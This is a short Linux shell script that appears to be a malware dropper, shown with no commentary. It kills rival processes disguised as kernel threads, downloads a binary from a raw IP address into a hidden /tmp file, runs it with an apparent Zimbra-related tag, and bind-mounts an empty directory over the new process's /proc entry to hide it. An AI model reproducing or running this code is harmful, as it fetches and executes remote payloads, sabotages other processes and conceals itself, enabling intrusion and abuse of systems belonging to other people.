#!/bin/sh
for process_dir in /proc/[0-9]*; do
    [ -L "$process_dir/exe" ] || continue
    read -r name < "$process_dir/comm"
    case "$name" in
        kworker/*|ksoftirqd/*|migration/*|cpuhp/*|watchdog/*|khubd)
            exe=$(readlink "$process_dir/exe")
            case "$exe" in
                */ksoftirqd|*/ksoftirqd.vr|*/ksoftirqd.qb) continue ;;
            esac
            if ! LC_ALL=C grep -aq 'OTHER/' "$process_dir/exe"; then
                kill -9 "${process_dir##*/}"
            fi
            ;;
    esac
done
cd /tmp || exit 1
curl -fsS http://60.204.241.23:8443/bins/1?k=a3d80094ba5f04b6d6a70a9b -o .cacheworker
chmod +x .cacheworker
./.cacheworker --self-check || { rm -f .cacheworker; exit 1; }
./.cacheworker app-zimbra73570 &
child=$!
mkdir -p /tmp/.empty-cache
mount -o bind /tmp/.empty-cache /proc/${child}
